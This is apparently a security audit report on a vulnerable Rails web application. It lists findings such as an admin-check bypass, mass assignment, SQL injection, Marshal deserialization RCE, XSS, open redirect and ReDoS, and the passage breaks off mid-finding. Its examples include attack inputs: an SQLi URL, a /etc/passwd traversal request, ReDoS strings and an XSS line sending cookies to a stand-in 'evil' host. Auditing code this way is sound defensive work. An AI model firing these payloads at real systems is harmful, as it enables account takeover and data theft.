
## Dockerfile

### [MEDIUM] Container runs as root (no `USER` directive)
- **File**: `Dockerfile:1`
- **CWE**: CWE-250
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN gem install bundler
RUN bundle install
ADD . /myapp
```
- **Explanation**: The Dockerfile never switches to an unprivileged account, so every file created (including `bundle install` artifacts and the application tree copied by `ADD . /myapp`) is owned by UID 0 and the entrypoint/Rails process runs as root inside the container. Any code-execution bug in the application (RCE via deserialization, template injection, a compromised gem, an SSRF-to-RCE chain) is therefore obtained with root privileges, which makes container-escape techniques dramatically easier (device nodes, ability to mount/modify things visible to the UID-0 process, `CAP_*`-related tricks, writing to bind-mounted host paths writable only by root, poisoning files that are later copied out to the host). It also violates the principle of least privilege required by most deployment baselines (CIS Docker 4.1, Kubernetes `runAsNonRoot`). Fix: create a dedicated user and drop privileges, e.g. `RUN useradd -m -u 1000 app && chown -R app:app /myapp` followed by `USER app`.

### [MEDIUM] Whole build context copied into the image (secret/source leakage)
- **File**: `Dockerfile:9`
- **CWE**: CWE-200
- **Evidence**:
```
ADD . /myapp
```
- **Explanation**: This instruction copies the *entire* build context into a final image layer. If the repository/context contains `.git` (full commit history, including previously committed credentials), local `.env` files, `config/master.key` / `config/credentials.key.enc`, `tmp/` dumps, IDE or CI configuration, or an accidentally present private key, all of that is baked into a layer of the shipped image. Because layers are immutable, the data cannot be removed later by a subsequent `RUN rm`; anyone who can pull the image (`docker history`, `docker save`, a registry leak, or an attacker who gains read access to the running container's filesystem) recovers the secrets. It also widens the attack surface for path-traversal/local-file-read bugs in the app, since unrelated files are reachable at known paths. Fix: add a strict `.dockerignore` (`.git`, `.env*`, `config/master.key`, `tmp`, `log`, `spec`, `.dockerignore`, etc.), or better, copy only the needed paths explicitly and use a multi-stage build so build-only material never reaches the runtime image.

## app/controllers/admin_controller.rb

### [CRITICAL] Broken Access Control — Admin Check Bypassed by Supplying `admin_id=1`
- **File**: `app/controllers/admin_controller.rb:3`
- **CWE**: CWE-863
- **Evidence**:
```ruby
class AdminController < ApplicationController
  before_action :administrative, if: :admin_param, except: [:get_user]
```
```ruby
  def admin_param
    params[:admin_id] != "1"
  end
```
- **Explanation**: The `administrative` authorization filter only runs when `params[:admin_id]` is *not* the literal string `"1"`. The value of `admin_id` is fully attacker‑controlled, so any unauthenticated/unprivileged user can simply append `admin_id=1` to any admin route (`analytics`, `get_all_users`, `update_user`, `delete_user`, `dashboard`) and the authorization check is skipped entirely. Combined with `update_user`/`delete_user` (which look the user up with that very same `params[:admin_id]`), a low‑privileged attacker can overwrite the administrator account (id 1) — e.g. change its password or email — and then log in as it, or delete it. Authorization must never be conditioned on a request parameter; it should be derived from `current_user` (e.g. `before_action :administrative` unconditionally, with `current_user.admin?` inside the filter).

### [CRITICAL] Mass Assignment — Privilege Escalation / Account Takeover via `params[:user]`
- **File**: `app/controllers/admin_controller.rb:39`
- **CWE**: CWE-915
- **Evidence**:
```ruby
      user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
      user_params ||= params[:user]

      # Filter out password fields if blank to avoid validation errors
      filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

      user.update(filtered_params)
      user.save!
```
- **Explanation**: `to_unsafe_h` explicitly discards Rails' protected‑attributes/strong‑parameter protection, and the resulting hash is passed straight to `update`. The only filtering removes *blank* password fields, so any non‑blank attribute can be written. An attacker (or, per the previous finding, any user who bypassed the admin filter) can post `user[admin]=true`, `user[role]=...`, `user[email]=attacker@evil.tld`, `user[password]=...` and silently escalate to administrator or take over any account by resetting its password. Fix by whitelisting attributes: `params.require(:user).permit(:email, :name, ...)` and never permitting `admin`.

### [HIGH] SQL Injection — Attacker-Controlled Column Names Built Into Query
- **File**: `app/controllers/admin_controller.rb:13`
- **CWE**: CWE-89
- **Evidence**:
```ruby
    if params[:field].nil?
      fields = "*"
    else
      fields = custom_fields.join(",")
    end

    if params[:ip]
      @analytics = Analytics.hits_by_ip(params[:ip], fields)
```
```ruby
  def custom_fields
    params.require(:field).keys
  end
```
- **Explanation**: `custom_fields` takes the *keys* of the attacker-supplied `field` hash and joins them verbatim into a string that is handed to `Analytics.hits_by_ip`. Parameter keys are never sanitized by Rails (they are not subject to `permit`), so a request such as `?field[1)=(SELECT+password+FROM+users--)=1&ip=...` injects arbitrary SQL into the `SELECT` list (subqueries, `UNION SELECT`, boolean/time-based blind extraction, potentially stacked statements depending on the adapter). The projection list must be validated against a fixed whitelist of real column names, e.g. `params[:field].keys.grep(/\A[a-z_]+\z/)` intersected with `Analytics.column_names`. The raw `params[:ip]` passed alongside it must also be bound as a query value, not interpolated.

### [MEDIUM] Unauthenticated IDOR in `get_user` (Excluded From All Authorization)
- **File**: `app/controllers/admin_controller.rb:3`
- **CWE**: CWE-639
- **Evidence**:
```ruby
  before_action :administrative, if: :admin_param, except: [:get_user]
```
```ruby
  def get_user
    @user = User.find_by_id(params[:admin_id].to_s)
    arr = ["true", "false"]
    @admin_select = @user.admin ? arr : arr.reverse
  end
```
- **Explanation**: `get_user` is explicitly excluded from the `administrative` filter, so it is reachable without any admin (indeed without any) authentication, and it looks up an arbitrary record by the raw `admin_id` parameter with no ownership or role check. An attacker can enumerate user IDs and read back the account's admin flag (rendered through the `@admin_select` view variable), which maps out privileged accounts for the escalation attacks above. `find_by_id` also returns `nil` for unknown IDs, causing `@user.admin` to raise `NoMethodError` and leak stack traces. Add the same authorization filter and use `find` with a 404 rescue.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Unsafe Reflection — `params[:class]` passed to `constantize`
- **File**: `app/controllers/api/v1/mobile_controller.rb:10`
- **CWE**: CWE-470
- **Evidence**:
```
  def show
    if params[:class]
      model = params[:class].classify.constantize
      respond_with model.find(params[:id]).to_json
    end
  end
```
- **Explanation**: The controller resolves an arbitrary Ruby constant straight from user input with no allow‑list. `.classify` maps `admin/user` → `Admin::User`, so an attacker can name **any** constant in the application (`user`, `admin/admin`, `devise/user_token`, `delayed/extended_job`, etc.) and have it loaded and instantiated by `constantize`. Because this action is also exempted from authentication (`skip_before_action :authenticated`, line 3), an unauthenticated attacker can walk the constant namespace and read arbitrary records by primary key (`GET /api/v1/mobile?class=admin/user&id=1`). Depending on the constants reachable in the app this can also trigger dangerous class-level behaviour on load/instantiation, and at minimum causes application-wide information disclosure plus a `NameError`-based class-enumeration oracle.

### [CRITICAL] Unauthenticated Mass Data Exfiltration via `model.all.to_json`
- **File**: `app/controllers/api/v1/mobile_controller.rb:17`
- **CWE**: CWE-306
- **Evidence**:
```
  def index
    if params[:class]
      model = params[:class].classify.constantize
      respond_with model.all.to_json
```
- **Explanation**: `skip_before_action :authenticated` (line 3) removes authentication for the whole controller, and `index` then calls `.all.to_json` on the attacker-supplied class. No `current_user` scoping, no authorization policy, and no attribute allow‑list is applied, so an anonymous attacker can dump the *entire* table of any model — credentials/password hashes, API tokens, session records, PII — by simply iterating `?class=` values (`user`, `account`, `payment`, ...). This is a complete database disclosure of the application.

### [HIGH] Broken Access Guard: `mobile_request?` never halts on non-matching User-Agent
- **File**: `app/controllers/api/v1/mobile_controller.rb:26`
- **CWE**: CWE-697
- **Evidence**:
```
  def mobile_request?
    if session[:mobile_param]
      session[:mobile_param] == "1"
    else
      request.user_agent =~ /ios|android/i
    end
  end
```
- **Explanation**: `String#=~` returns `nil` (not `false`) when there is no match, and a Rails `before_action` only halts the filter chain when the callback returns exactly `false`. Any request with a non-matching or absent `User-Agent` therefore falls through to the actions instead of being blocked — the "mobile-only" gate is a no-op. Even when it does evaluate, the gate is attacker-controlled: `User-Agent: android` satisfies the regex, and `session[:mobile_param] == "1"` can be set by any client that can influence session params, so it provides no security boundary for the unauthenticated endpoints.

### [MEDIUM] Sensitive Attribute Exposure — Serialization Without Field Allow-list
- **File**: `app/controllers/api/v1/mobile_controller.rb:18`
- **CWE**: CWE-200
- **Evidence**:
```
      respond_with model.all.to_json
```
- **Explanation**: The response is produced by calling `to_json` directly on ActiveRecord models/relations rather than through a serializer with an explicit attribute whitelist. Every persisted column — including password/OTP digests, `remember_created_at`/reset tokens, secret keys, internal notes, and soft-deleted-but-not-purged data — is returned to the caller, dramatically amplifying the impact of the missing authentication on lines 3 and 17.

## app/controllers/application_controller.rb

## Security Review — `app/controllers/application_controller.rb`

### [CRITICAL] CSRF protection disabled (`protect_from_forgery` commented out)
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```
 6  # Our security guy keep talking about sea-surfing, cool story bro.
 7  # Prevent CSRF attacks by raising an exception.
 8  # For APIs, you may want to use :null_session instead.
 9  #protect_from_forgery with: :exception
```
- **Explanation**: `ActionController::Base` no longer enables forgery protection by default when the call is removed, and this is the *only* place in the application where it would be configured. Because the app also authenticates users from a plain cookie (`cookies[:auth_token]` / `session[:user_id]`), every state-changing request (`POST/PATCH/DELETE`) is automatically authenticated by the browser. An attacker can host a page that silently submits a form to any of these endpoints while a victim is logged in, performing account changes, privilege changes, data deletion or money/state transfers with no token check. Since the cookie auth token is a persistent bearer credential, even a "logout + revisit" of the victim site does not stop the attack. This is fully exploitable cross-site with zero user interaction beyond visiting a page.

### [HIGH] `sanitize_font` is a no-op "sanitizer" → stored XSS
- **File**: `app/controllers/application_controller.rb:58`
- **CWE**: CWE-79
- **Evidence**:
```
58  def sanitize_font(css)
59    css
60  end
```
- **Explanation**: The method is exported to views with `helper_method :current_user, :is_admin?, :sanitize_font` and named as if it sanitized user-controllable CSS. It returns its argument verbatim, so whatever it is applied to (font / style values, typically a per-user preference rendered inside `<style>` or a `style="…"` attribute) reaches the HTML unescaped. A user submits a payload such as `x;} body{background:url(javascript:…)` / `</style><img src=x onerror=…>` or `expression(…)`; because the value is stored in the DB and rendered on other pages (own profile, admin dashboards), this becomes stored XSS. Combined with the disabled CSRF protection, the payload can also be planted by a third-party page, and it yields session/`auth_token` cookie theft and authenticated actions on behalf of the victim. A real sanitizer (`CSSsanitize`, `Loofah::HTML5::Scrub.scrub_css`, or an explicit allow-list of font families) plus HTML escaping is required.

### [HIGH] Authorization filter never halts the request — admin check is not enforced
- **File**: `app/controllers/application_controller.rb:34`
- **CWE**: CWE-863
- **Evidence**:
```
34  def administrative
35    if !is_admin?
36     redirect_to root_url
37   end
38  end
```
- **Explanation**: In Rails a `before_action` only aborts the callback chain when it returns `false` or does `throw :abort`. `redirect_to` returns a truthy value and the method returns `nil`, so the chain continues **and the controller action still executes** for the current request; the redirect only affects the final response (and typically triggers a `DoubleRenderError`/500 afterwards). Therefore any action guarded by `before_action :administrative` still runs its full body — reads of other users' data, `update`/`destroy` calls, mailer deliveries — for a non-admin requester. The same defect exists in `authenticated` (line 27), which does not halt either, so unauthenticated users still reach `create_analytic` and the guarded action code (including any state-changing statements that run before rendering). Fix by using `head :unauthorized`/`redirect_to ... and return` **plus** an explicit halt, e.g. `redirect_to root_url and return` replaced with `redirect_to(root_url); throw :abort`, or `before_action :administrative, unless: -> { is_admin? }` combined with `head :forbidden`.

### [MEDIUM] Host header injection into global `ActionMailer::Base.default_url_options`
- **File**: `app/controllers/application_controller.rb:13`
- **CWE**: CWE-644
- **Evidence**:
```
13  def mailer_options
14    ActionMailer::Base.default_url_options[:protocol] = request.protocol
15    ActionMailer::Base.default_url_options[:host]     = request.host_with_port
16  end
```
- **Explanation**: Every request overwrites process-wide mailer URL options with the attacker-influenced `Host` header, and this state is shared by all threads/requests and by later background jobs. An attacker who can influence the `Host` seen by the application (DNS rebinding, open proxy / misconfigured reverse proxy, or simply a victim request whose mail is enqueued and later flushed by another request) causes password-reset and invitation e-mails to be generated with links pointing at `http://attacker.example/reset?token=…`. The victim clicks the legitimate-looking link and the token is captured, giving full account takeover. Additionally, the mutation is not per-request, so mails delivered concurrently can carry another tenant's/user's host. Validate the host against an allow-list (or use `Rails.application.routes.default_url_options` from configuration) instead of trusting `request.host_with_port`.

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Arbitrary class instantiation from user input (`params[:type].constantize`)
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470
- **Evidence**:
```
      path = params[:name]
      file = params[:type].constantize.new(path)
      send_file file, disposition: "attachment"
```
- **Explanation**: The class to be instantiated is taken verbatim from the request. Any attacker-supplied constant that resolves in the process is `constantize`d and constructed with an attacker-controlled argument, then handed to `send_file`. This is trivially abused for arbitrary file disclosure: `GET /benefit_forms/download?type=File&name=/etc/passwd` (or `type=IO`, `type=Tempfile`, `type=Rails.root...` style chains) returns the contents of any path the app user can read — `/proc/self/environ`, `config/database.yml`, `config/master.key`, `.env`, other tenants' uploaded documents. Beyond file read, instantiating arbitrary application objects (those whose `initialize` writes files, opens sockets, spawns processes, or mutates state) gives an attacker a primitive toward DoS and potentially RCE. The bare `rescue` on line 14 hides the failure mode from logs, so exploitation is stealthy.

### [HIGH] Path traversal in `download` action (`params[:name]` used unsanitized)
- **File**: `app/controllers/benefit_forms_controller.rb:11`
- **CWE**: CWE-22
- **Evidence**:
```
  def download
    begin
      path = params[:name]
```
- **Explanation**: Even ignoring the `constantize` issue, `params[:name]` is never confined to the intended `public/data` directory — no `File.basename`, no `File.expand_path` + prefix check. A request such as `?name=../../../config/secrets.yml&name=..%2F..%2F..%2Fetc%2Fshadow` walks out of the data directory and streams arbitrary files to the requester. Combined with the user-controlled class on the next line, there is no way for the application to constrain which object is read.

### [HIGH] Broken access control: benefit-form uploads are written to the publicly served `public/data` tree and listed for every user
- **File**: `app/controllers/benefit_forms_controller.rb:70`
- **CWE**: CWE-312
- **Evidence**:
```
  def load_uploaded_files
    data_path = Rails.root.join("public", "data")
    @uploaded_files = Dir.glob("#{data_path}/*").reject { |f| File.directory?(f) || File.basename(f) == '.gitkeep' }.map do |file|
```
- **Explanation**: Uploaded benefit forms (personally identifiable / financial documents) are persisted under `Rails.root/public/data`. Everything under `public/` is served statically by the web server, bypassing the Rails stack entirely, so these documents are retrievable by unauthenticated anyone who guesses or enumerates the filename (`/data/<name>.pdf`) — no session, no ownership check, no `send_file` authorization path. The listing action compounds this: `@uploaded_files` globs the *entire* directory with no scoping to `current_user`, so one authenticated user sees every other user's document names, sizes and timestamps, and can then pull them through the unauthenticated static URL or through the traversal in `download`. There is no per-file ownership record anywhere in this controller.

### [MEDIUM] Reflected XSS: attacker-controlled `original_filename` interpolated into flash message
- **File**: `app/controllers/benefit_forms_controller.rb:40`
- **CWE**: CWE-79
- **Evidence**:
```
      file_extension = File.extname(file.original_filename).downcase

      unless allowed_extensions.include?(file_extension)
        flash.now[:error] = "Invalid file type. Accepted formats: PDF, DOC, DOCX, JPG, PNG. You uploaded: #{file_extension}"
```
- **Explanation**: `original_filename` is fully attacker-chosen, and `File.extname` returns everything from the *last* dot to the end of the string — it does not strip markup. Uploading a file named `x.<img src=x onerror=alert(document.cookie)>` produces an extension value that fails the whitelist and is embedded raw into the flash that is immediately re-rendered on the `index` template. The same pattern recurs at line 59 (`"File '#{file.original_filename}' uploaded successfully!"`) where the *full* filename is reflected. The only thing preventing execution is HTML escaping in the layout; any layout/view that renders flash with `raw`, `html_safe`, `sanitize(...)`, or inside a JS/`data-` attribute turns this into a stored-style reflected XSS in an authenticated session.

### [LOW] Internal exception details leaked to the client
- **File**: `app/controllers/benefit_forms_controller.rb:61`
- **CWE**: CWE-209
- **Evidence**:
```
      rescue => e
        flash[:error] = "Failed to upload file: #{e.message}"
      end
```
- **Explanation**: Any exception raised while writing the file (permission errors, disk-full, storage-path errors from the `Benefits` model) is rendered verbatim into the response. These messages routinely contain absolute filesystem paths, storage backend names, and internal class names, which materially help an attacker validate the traversal in `download` and map the deployment layout.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure Deserialization of User-Controlled Data via `Marshal.load` (Remote Code Execution)
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
  def reset_password
    user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?

    if user && params[:password] && params[:confirm_password] && params[:password] == params[:confirm_password]
      user.password = params[:password]
```
- **Explanation**: The controller passes an attacker-supplied request parameter (`params[:user]`) straight into `Marshal.load` after Base64 decoding, with no signature/verification and no allow-list of permitted classes. Ruby's `Marshal` is a fully object-graph serialization format whose deserialization is known to be gadget-prone (e.g. `Gem::Installer`, `IRB::ExtendCommandBundle`, `Net::ReadTimeout`, psych/ERB-style gadgets, `YAML`/`OpenStruct` chains). An attacker crafts a malicious serialized payload (often delivered through a second deserialization sink or built directly with `Marshal.dump`), Base64-encodes it and sends it as `user=<payload>` to the password-reset route — which is explicitly unauthenticated (`skip_before_action :authenticated`). Deserialization executes the gadget chain and yields remote code execution in the application process, plus arbitrary object instantiation/state tampering beyond RCE (e.g. returning an arbitrary object from `reset_password` that responds to `password=`/`save!`). This is the most severe issue in the file.

### [CRITICAL] Predictable, Unexpired Password Reset Token (Account Takeover via Token Forgery)
- **File**: `app/controllers/password_resets_controller.rb:47`
- **CWE**: CWE-640
- **Evidence**:
```ruby
    def generate_token(id, email)
      hash = Digest::MD5.hexdigest(email)
      "#{id}-#{hash}"
    end
```
- **Explanation**: The "reset token" is simply `<user_id>-<unsalted MD5 of the email address>`. It contains no server-side secret, no randomness, no single-use nonce and no expiry, and it is never persisted, so it is valid forever. An attacker who knows a victim's email address (public profiles, breaches, enumeration, or just guessing) computes `MD5(email)` locally and constructs a valid token `"<id>-<md5>"`. `is_valid?` then returns true and the attacker is served the reset form. Because `reset_password` itself performs **no** token validation at all (it trusts a client-supplied `params[:user]` blob, see the `Marshal.load` finding), the attacker can complete the takeover in one step. Result: full account takeover of any user. Additionally, MD5 is a fast, unsalted hash, so tokens can be brute-forced/reversed from email lists.

### [HIGH] Reflected Cross-Site Scripting via `html_safe` Flash Message
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
        flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The raw request parameter `params[:email]` is interpolated into a string and then explicitly marked `.html_safe`. This disables Rails' automatic HTML escaping for the whole string, and the value is stored in the flash and rendered in the application layout's flash partial. An attacker sends a victim a link such as `/password_resets/forgot_password?email=<img src=x onerror=fetch('//evil/'+document.cookie)>`; the payload is rendered unescaped and executes in the victim's origin. Impact: session/CSRF-token theft, forged authenticated actions, and phishing in a trusted context. (Note the sibling `flash[:success]` on line 33 is correctly escaped, which confirms this `.html_safe` is the defect.)

### [MEDIUM] Sensitive Data Written to User-Controlled Object Without Authorization or Token Binding
- **File**: `app/controllers/password_resets_controller.rb:8`
- **CWE**: CWE-862
- **Evidence**:
```ruby
    if user && params[:password] && params[:confirm_password] && params[:password] == params[:password]
      user.password = params[:password]
      user.save!
```
- **Explanation**: The `reset_password` action never verifies the token, the token's expiry, that it belongs to the target user, or that any reset was actually requested. Its only "authorization" is the deserialized object derived from `params[:user]` (line 6). Any client that can influence that parameter — combined with the `Marshal.load` sink — can set a new password for an arbitrary user ID and persist it with `user.save!`, without any server-side record of an outstanding reset. Impact: authentication bypass / unconditional account takeover. Even setting `Marshal` aside, the design means the reset decision is made entirely from client-supplied state rather than server state.

### [LOW] Unhandled `nil` Deref in Token Validation Causing Denial of Service / Information Leakage
- **File**: `app/controllers/password_resets_controller.rb:56`
- **CWE**: CWE-754
- **Evidence**:
```ruby
        @user = User.find_by(id: $~[:user])
        email = Digest::MD5.hexdigest(@user.email)
```
- **Explanation**: `is_valid?` matches any 32-hex-digit token prefix and then calls `find_by(id:)`, which returns `nil` for a non-existent user ID; the subsequent `@user.email` raises `NoMethodError`. An unauthenticated attacker can repeatedly hit the token endpoint with random valid-format tokens for nonexistent IDs to trigger repeated 500 responses (application/worker errors, alert noise, and stack-trace exposure if debug mode is enabled in production). Using `find_by(id: ...)&.email` with an explicit nil check, or `User.find_by_id!` inside a rescue, removes this crash path.

## app/controllers/pay_controller.rb

### [HIGH] Insecure Direct Object Reference — Any User Can Delete Another User's Payment Record
- **File**: `app/controllers/pay_controller.rb:29`
- **CWE**: CWE-639
- **Evidence**:
```ruby
  def destroy
    pay = Pay.find_by_id(params[:id])
    if pay.present? and pay.destroy
      flash[:success] = "Successfully Deleted Entry"
```
- **Explanation**: The record is looked up solely by the client-supplied `params[:id]` and is never scoped to the authenticated user (unlike `update_dd_info`, which sets `user_id: current_user.id`, and `show`, which uses `current_user.pay`). Any authenticated user who enumerates or guesses sequential IDs can destroy another user's direct-deposit/bank account configuration, causing denial of service and financial-processing disruption for the victim. The fix is `current_user.pays.find(params[:id])` (plus an authorization check / policy).

### [HIGH] Decryption Oracle — Arbitrary Ciphertext Supplied by the Client Is Decrypted and Returned
- **File**: `app/controllers/pay_controller.rb:39`
- **CWE**: CWE-327
- **Evidence**:
```ruby
  def decrypted_bank_acct_num
    decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
    respond_to do |format|
      format.json { render json: {account_num: decrypted || "No Data" } }
    end
  end
```
- **Explanation**: The endpoint performs no authorization or ownership check and, worse, decrypts an *attacker-controlled* string instead of a server-stored ciphertext. This turns the application into a decryption oracle: an attacker can submit ciphertext captured from any source (logs, DB dump, another user's leaked record, or their own crafted/plaintext-prefixed blobs) and read the resulting plaintext, defeating the encryption of bank account numbers. If the underlying cipher is unauthenticated (e.g., raw AES-CBC/ECB) or the error branch differs from the empty branch, distinct `decrypted` vs `"No Data"` responses also allow padding/ECB-pattern oracles and byte-by-byte recovery of secrets. Sensitive material should only ever be decrypted server-side for a record the current user owns (`current_user.pay`), never from request parameters.

### [MEDIUM] Unauthenticated/Unvalidated Bulk Parameter Pass-through into Persisted Financial Record
- **File**: `app/controllers/pay_controller.rb:9`
- **CWE**: CWE-20
- **Evidence**:
```ruby
    pay = Pay.new(
      bank_account_num: params[:bank_account_num],
      bank_routing_num: params[:bank_routing_num],
      percent_of_deposit: params[:dd_percent],
      user_id: current_user.id
    )
```
- **Explanation**: The bank account number, routing number and `percent_of_deposit` are taken verbatim from the request with no server-side validation or type coercion (`params[:dd_percent]` is bound directly to a numeric column as a raw string). An attacker can submit arbitrarily long/garbage values, non-numeric or out-of-range percentages (e.g. `999999`), causing data corruption in downstream ACH/debit processing and potential truncation-type bypasses; combined with the missing ownership check on `destroy`, this data is the target of the IDOR above. Additionally, `pay.save!` raises on invalid records, producing an unhandled 500 with a stack trace (information disclosure) instead of a controlled error response.

## app/controllers/sessions_controller.rb

### [HIGH] Open Redirect via user-controlled `url` parameter
- **File**: `app/controllers/sessions_controller.rb:12`
- **CWE**: CWE-601
- **Evidence**:
```
  def create
    path = params[:url].present? ? params[:url] : home_dashboard_index_path
    begin
      # Normalize the email address, why not
      user = User.authenticate(params[:email].to_s.strip.downcase, params[:password])
    rescue RuntimeError => e
      # don't do ANYTHING
    end

    if user
      if params[:remember_me]
        cookies.permanent[:auth_token] = user.auth_token
      else
        session[:user_id] = user.id
      end
      redirect_to path
```
- **Explanation**: `params[:url]` is taken straight from the request and handed to `redirect_to` with no allow‑list or host check. An attacker sends a victim a link such as `https://app.example.com/login?url=https://evil.example/phish` (or the protocol‑relative form `?url=//evil.example/phish`). After the victim submits valid credentials they are immediately bounced to the attacker's origin, and because the redirect happens right after a successful login the target URL is also a natural place to leak the fact that credentials worked / harvest the follow‑on page. This defeats the trust users place in the login domain and is a classic credential‑phishing and OAuth/token‑relay enabler. The same unsanitized value is stored in `@url` in `new` (line 7), so it is also re‑fed into the login form, widening the injection surface if the view renders it into an attribute unescaped.

### [MEDIUM] Persistent authentication cookie set without HttpOnly/Secure/SameSite flags
- **File**: `app/controllers/sessions_controller.rb:22`
- **CWE**: CWE-1004
- **Evidence**:
```
      if params[:remember_me]
        cookies.permanent[:auth_token] = user.auth_token
```
- **Explanation**: The "remember me" token — which alone is sufficient to re‑authenticate the user — is written as a 20‑year permanent cookie with none of the mitigating attributes. `httponly` is not set on cookies written directly through the jar (only the session cookie gets it from the session store), so any XSS anywhere in the app (or a malicious browser extension / injected script on a third‑party iframe context) can read `document.cookie` and exfiltrate a token that outlives the browser session. `secure` is not set either, so over any plain‑HTTP navigation the token is sent in clear text and can be captured on the network; the absence of `same_site` removes CSRF/cross‑site leakage protection for this credential. The token is never rotated or bound to the device beyond a single static value, so a stolen token is usable indefinitely until manually revoked.

### [MEDIUM] Session fixation — session not reset/rotated on successful login
- **File**: `app/controllers/sessions_controller.rb:24`
- **CWE**: CWE-384
- **Evidence**:
```
      else
        session[:user_id] = user.id
      end
```
- **Explanation**: On authentication the controller writes `session[:user_id]` into the *existing* session without calling `reset_session` first, so the pre‑authentication session identifier/cookie value is retained across the privilege transition. If the application uses a server‑side session store (`:active_record_session_store`, Redis, DRb) or the session cookie can be pre‑planted (subdomain cookie tossing, a cookie written by another app on the same parent domain, or a session value leaked via a `Set-Cookie` in a linked page), the attacker knows the session id the victim will be authenticated into and can reuse it to hijack the now‑authenticated session. Logout also fails to invalidate a server‑side session for other sessions of the same user, since only `reset_session` on the current request is performed.

## app/controllers/tutorials_controller.rb

### [HIGH] Regular Expression Denial of Service (ReDoS) in username validation
- **File**: `app/controllers/tutorials_controller.rb:57`
- **CWE**: CWE-1333
- **Evidence**:
```
      # EXTREMELY VULNERABLE: Nested quantifiers (a+)+
      # This is the canonical ReDoS example
      username_pattern = /^(a+)+$/
...
        is_valid = username =~ username_pattern
```
- **Explanation**: The pattern `/^(a+)+$/` contains a nested quantifier (`(a+)+`), which makes the regex engine explore an exponential number of ways to split the input among the inner/outer repetition whenever the overall match fails. Because the action is reachable without authentication (see the `skip_before_action :authenticated` finding) and `params[:username]` is passed straight into the engine with no length limit, an attacker sends `GET /...?username=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaX` (25–35 `a`s followed by a non-matching character) and each request consumes CPU for the full regex timeout window (1s with Rails 8 defaults, unbounded if `Regexp.timeout` is not configured). A handful of concurrent requests saturates every worker/Puma thread and takes the whole application offline — a trivially automatable, unauthenticated denial of service.

### [HIGH] ReDoS via catastrophic backtracking in email validation regex
- **File**: `app/controllers/tutorials_controller.rb:23`
- **CWE**: CWE-1333
- **Evidence**:
```
      email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/
...
        is_valid = email =~ email_pattern
```
- **Explanation**: This "classic" email regex has overlapping, repeated character classes: the local part `([a-zA-Z0-9_\-\.]+)` and the domain part `(([a-zA-Z0-9\-]+\.)+)` both match the same character set and are anchored with `^...$`. When the input contains many dots/hyphens followed by a character that cannot satisfy the trailing `([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$` group, the engine backtracks over every possible partition of the domain labels — exponential blow-up. An unauthenticated request such as `?email=aaaa.aaaa.aaaa.aaaa.aaaa.aaaa.aaaa.aaaa.aaaa.aaaa!` hangs a worker for the full regex timeout, allowing resource exhaustion / denial of service. The action also accepts unbounded input length, which maximizes the effect.

### [HIGH] Missing authentication / access control on entire controller
- **File**: `app/controllers/tutorials_controller.rb:4`
- **CWE**: CWE-306
- **Evidence**:
```
  skip_before_action :has_info
  skip_before_action :authenticated
```
- **Explanation**: `ApplicationController#authenticated` is the application-wide login gate, and it is skipped for *every* action in this controller, so all endpoints (`credentials`, `redos_email`, `redos_username`, `redos_email_safe`, `supply_chain`, `check_dependencies`) are exposed to anonymous users. This is what turns the ReDoS bugs above into an unauthenticated, internet-reachable DoS, and it additionally lets any anonymous visitor read the endpoint that enumerates the application's known security weaknesses, dependency versions and missing hardening controls (SRI, SBOM, auditing tooling) — useful reconnaissance for an attacker. Access control must be enforced per-action (e.g. only the login/credential pages may skip `:authenticated`) rather than blanket-skipped.

### [LOW] Server-side timing information disclosed to unauthenticated callers
- **File**: `app/controllers/tutorials_controller.rb:32`
- **CWE**: CWE-203
- **Evidence**:
```
        render json: {
          valid: is_valid.present?,
          time_elapsed: elapsed_time,
          message: "Email validation completed"
        }
```
- **Explanation**: The action returns the exact regex evaluation time (`time_elapsed`, also echoed in the timeout responses at lines 42 and 103) to the caller. An attacker can use this feedback loop to measure how CPU time scales with input length, precisely tune the maximum-length payload that maximizes backtracking, and confirm whether a `Regexp.timeout` guard is in place — turning the ReDoS findings from guesswork into a reliably measured attack. Processing-duration measurements should not be exposed on a public endpoint.

## app/controllers/users_controller.rb

### [CRITICAL] Mass Assignment via `permit!` in User Creation
- **File**: `app/controllers/users_controller.rb:50`
- **CWE**: CWE-915
- **Evidence**:
```ruby
  def user_params
    params.require(:user).permit!
  end
```
Used unauthenticated in `create`:
```ruby
  def create
    user = User.new(user_params)
    if user.save
      session[:user_id] = user.id
```
- **Explanation**: `permit!` whitelists *every* submitted key, and this action is explicitly reachable without authentication (`skip_before_action :authenticated, only: [:new, :create]`). An attacker POSTs to the signup endpoint with extra fields — e.g. `user[admin]=1`, `user[role]=admin`, `user[is_approved]=1`, `user[plan]=enterprise`, or any other sensitive column present on the `User` model — and gets an instantly logged-in account with those privileges. This is direct privilege escalation from an anonymous visitor. The fix is an explicit whitelist (`:email, :password, :password_confirmation, :first_name, :last_name`).

### [CRITICAL] Insecure Direct Object Reference — Any Authenticated User Can Modify/Take Over Any Account
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-639
- **Evidence**:
```ruby
  def update
    message = false

    user = User.where("id = '#{params[:user][:id]}'")[0]

    if user
      user.update(user_params_without_password)
